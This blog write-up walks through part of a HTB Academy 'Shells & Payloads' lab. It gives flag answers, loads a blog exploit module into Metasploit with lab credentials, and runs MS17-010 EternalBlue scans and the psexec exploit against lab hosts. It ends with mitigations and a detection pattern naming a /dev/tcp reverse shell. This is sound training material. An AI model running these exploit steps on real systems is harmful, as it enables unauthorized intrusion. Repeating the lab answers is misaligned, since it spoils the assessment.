![Figure 35.1 — Lab execution and output verification (Page 35)](/assets/images/posts/htb-academy/shells-and-payloads/p035_01.png)
*Figure 35.1 — Lab execution and output verification (Page 35)*

![Figure 35.2 — Lab execution and output verification (Page 35)](/assets/images/posts/htb-academy/shells-and-payloads/p035_02.jpg)
*Figure 35.2 — Lab execution and output verification (Page 35)*


> **Lab Question (Page 36)**: What language is the shell written in that gets uploaded when using the 50064.rb exploit?
>
> **Flag / Answer**: `php`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

the nmap scan from the previous question revealed http service
active, let's try it.
Attempting to enter it directly:

Wont give much.

Let's link the 'Host-2' IP with the subdomain 'blog.inlanefreight.local' in the
pwnbox's '/etc/hosts':
```bash
sudo nano /etc/hosts
```
and we add '172.16.1.12 blog.inlanefreight.local'

Now that the subdomain is linked to the IP , let's enter the subdomain in the
browser:
`http://blog.inlanefreight.local/`

we get to this blog of 'Slade Wilson':

![Figure 36.1 — Lab execution and output verification (Page 36)](/assets/images/posts/htb-academy/shells-and-payloads/p036_01.jpg)
*Figure 36.1 — Lab execution and output verification (Page 36)*

![Figure 36.2 — Lab execution and output verification (Page 36)](/assets/images/posts/htb-academy/shells-and-payloads/p036_02.jpg)
*Figure 36.2 — Lab execution and output verification (Page 36)*


> **Lab Question (Page 37)**: Exploit the blog site and establish a shell session with the target OS. Submit the contents of /customscripts/flag.txt
>
> **Flag / Answer**: `B1nD_Shells_r_cool`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

let's enter the exploit mentioned from the previous question:

This is a Metasploit module.

![Figure 37.1 — Lab execution and output verification (Page 37)](/assets/images/posts/htb-academy/shells-and-payloads/p037_01.jpg)
*Figure 37.1 — Lab execution and output verification (Page 37)*

![Figure 37.2 — Lab execution and output verification (Page 37)](/assets/images/posts/htb-academy/shells-and-payloads/p037_02.jpg)
*Figure 37.2 — Lab execution and output verification (Page 37)*

![Figure 37.3 — Lab execution and output verification (Page 37)](/assets/images/posts/htb-academy/shells-and-payloads/p037_03.jpg)
*Figure 37.3 — Lab execution and output verification (Page 37)*


Let's download it:

As 'Lightweight.rb'.
Now let's install the module on the pwnbox's Metasploit:

```bash
mkdir -p ~/.msf4/modules/auxiliary/custom/
cp Lightweight.rb ~/.msf4/modules/auxiliary/custom/
```


Now let's start Metasploit:
```bash
msfconsole
```


In it:
reload_all
search Lightweight
we reload the installed modules, and look for our newly installed module:

![Figure 38.1 — Lab execution and output verification (Page 38)](/assets/images/posts/htb-academy/shells-and-payloads/p038_01.jpg)
*Figure 38.1 — Lab execution and output verification (Page 38)*

![Figure 38.2 — Lab execution and output verification (Page 38)](/assets/images/posts/htb-academy/shells-and-payloads/p038_02.jpg)
*Figure 38.2 — Lab execution and output verification (Page 38)*

![Figure 38.3 — Lab execution and output verification (Page 38)](/assets/images/posts/htb-academy/shells-and-payloads/p038_03.jpg)
*Figure 38.3 — Lab execution and output verification (Page 38)*

![Figure 38.4 — Lab execution and output verification (Page 38)](/assets/images/posts/htb-academy/shells-and-payloads/p038_04.jpg)
*Figure 38.4 — Lab execution and output verification (Page 38)*


Our module is at index 1:
```bash
use 1
```


Let's enter
options
to see what we need:


We need to set RHOSTS, and credentials.

![Figure 39.1 — Lab execution and output verification (Page 39)](/assets/images/posts/htb-academy/shells-and-payloads/p039_01.jpg)
*Figure 39.1 — Lab execution and output verification (Page 39)*

![Figure 39.2 — Lab execution and output verification (Page 39)](/assets/images/posts/htb-academy/shells-and-payloads/p039_02.jpg)
*Figure 39.2 — Lab execution and output verification (Page 39)*

![Figure 39.3 — Lab execution and output verification (Page 39)](/assets/images/posts/htb-academy/shells-and-payloads/p039_03.jpg)
*Figure 39.3 — Lab execution and output verification (Page 39)*


Let's start with the RHOSTS – we will insert the blog subdomain:
```bash
set RHOSTS blog.inlanefreight.local
```


We also need credentials for login - Looking back at the credentials file found in
'foothold':

We have the blog credentials 'admin:admin123!@#':
```bash
set USERNAME admin
set PASSWORD admin123!@#
```

When all the settings are set – run:
```bash
exploit
```


And we have a shell!
All we have to do is to cat the flag from the specified location:

![Figure 40.1 — Lab execution and output verification (Page 40)](/assets/images/posts/htb-academy/shells-and-payloads/p040_01.jpg)
*Figure 40.1 — Lab execution and output verification (Page 40)*

![Figure 40.2 — Lab execution and output verification (Page 40)](/assets/images/posts/htb-academy/shells-and-payloads/p040_02.jpg)
*Figure 40.2 — Lab execution and output verification (Page 40)*

![Figure 40.3 — Lab execution and output verification (Page 40)](/assets/images/posts/htb-academy/shells-and-payloads/p040_03.jpg)
*Figure 40.3 — Lab execution and output verification (Page 40)*

![Figure 40.4 — Lab execution and output verification (Page 40)](/assets/images/posts/htb-academy/shells-and-payloads/p040_04.jpg)
*Figure 40.4 — Lab execution and output verification (Page 40)*


> **Lab Question (Page 41)**: What is the hostname of Host-3?
>
> **Flag / Answer**: `SHELLS-WINBLUE`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

let's run nmap on 'Host-3' (which they tell us its '172.16.1.13'):
```bash
nmap 172.16.1.13
```


We have http, and smb.
Let's try the same smb scan used to obtain 'Host-1's hostname:
```bash
nmap -p 445 --script smb-os-discovery 172.16.1.13
```


Here it is.

![Figure 41.1 — Lab execution and output verification (Page 41)](/assets/images/posts/htb-academy/shells-and-payloads/p041_01.jpg)
*Figure 41.1 — Lab execution and output verification (Page 41)*

![Figure 41.2 — Lab execution and output verification (Page 41)](/assets/images/posts/htb-academy/shells-and-payloads/p041_02.jpg)
*Figure 41.2 — Lab execution and output verification (Page 41)*


> **Lab Question (Page 42)**: Exploit and gain a shell session with Host-3. Then submit the contents of C:\Users\Administrator\Desktop\Skills-flag.txt
>
> **Flag / Answer**: `One-H0st-Down!`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

as we established 'Host-3' is running SMB, let's check if we can use the
same 'MS17-010 – Eternal Blue' from 'Infiltrating Windows' section.
First let's determine the SMB version on the 'Host-3':
```bash
nmap -p 445 --script smb-protocols -sV 172.16.1.13
```


good – SMBv1.
Now let's open Metasploit in 'foothold' (the reverse shell to the pwnbox wont
work due to the current pivoting configuration 'host-3' wont reach the pwnbox,
only the opposite):
```bash
msfconsole
```
and determine if the host is vulnerable to the 'Eternal Blue':
```bash
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 172.16.1.13
```

```bash
run
```

![Figure 42.1 — Lab execution and output verification (Page 42)](/assets/images/posts/htb-academy/shells-and-payloads/p042_01.jpg)
*Figure 42.1 — Lab execution and output verification (Page 42)*

![Figure 42.2 — Lab execution and output verification (Page 42)](/assets/images/posts/htb-academy/shells-and-payloads/p042_02.png)
*Figure 42.2 — Lab execution and output verification (Page 42)*


Host is likely vulnerable. Let's proceed with the attack:
```bash
use exploit/windows/smb/ms17_010_psexec
set RHOSTS 172.16.1.13
set LHOST 172.16.1.5
exploit
```
where the LHOST is the 'footprint' IP:

We have a shell! Let's get the flag from it:
```bash
cat C:/Users/Administrator/Desktop/Skills-flag.txt
```

![Figure 43.1 — Lab execution and output verification (Page 43)](/assets/images/posts/htb-academy/shells-and-payloads/p043_01.jpg)
*Figure 43.1 — Lab execution and output verification (Page 43)*

![Figure 43.2 — Lab execution and output verification (Page 43)](/assets/images/posts/htb-academy/shells-and-payloads/p043_02.png)
*Figure 43.2 — Lab execution and output verification (Page 43)*


---

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

1. **Principle of Least Privilege (PoLP)**: Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).
2. **Input Validation & Parameterization**: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.
3. **Network Boundary Segmentation**: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.
4. **Telemetry & Threat Detection**: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).


---

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |
| :--- | :--- |
| **Primary Tactic** | Enterprise Penetration Testing & Adversary Simulation |
| **Mitre Techniques** | `T1059, T1071, T1027` |
| **Common Weakness Enumerations** | `CWE-78, CWE-94` |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |
| :--- | :--- | :--- | :--- |
| [`T1059`](https://attack.mitre.org/techniques/T1059/) | **Command and Scripting Interpreter** | `Execution` | Reverse shells via Bash, PowerShell, Python, PHP, Perl, and Ruby |
| [`T1071`](https://attack.mitre.org/techniques/T1071/) | **Application Layer Protocol** | `Command and Control` | Encrypted reverse shells over TLS (Socat, OpenSSL) |
| [`T1027`](https://attack.mitre.org/techniques/T1027/) | **Obfuscated Files or Information** | `Defense Evasion` | Base64 encoded payloads and living-off-the-land reverse shell launchers |


### Identified Common Weakness Enumerations (CWE)

- [`CWE-78`: Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html)
- [`CWE-94`: Improper Control of Generation of Code ('Code Injection')](https://cwe.mitre.org/data/definitions/94.html)


---

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Monitor process lineage for interactive shells (`sh`, `bash`, `cmd`, `powershell`) whose parent process is a non-shell daemon or network worker.
- Detect unencrypted interactive terminal sequences (e.g., `sh -i >& /dev/tcp/...` or `whoami` strings) in raw network stream inspection.
- Enforce egress network filtering permitting only required outbound business ports, blocking non-standard outbound TCP/UDP connections.


---

## Authoritative References & Recommended Reading

- [HTB Academy: Shells & Payloads](https://academy.hackthebox.com/module/115) — *Official Hack The Box curriculum track*
- [RevShells: Interactive Reverse Shell Generator](https://www.revshells.com/) — *Exhaustive repository of multi-language reverse shell one-liners*
- [PayloadsAllTheThings: Reverse Shells](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md) — *Technical reverse and bind shell tradecraft*
- [Metasploit Docs — How to use msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html) — *Metasploit payload compiler reference*

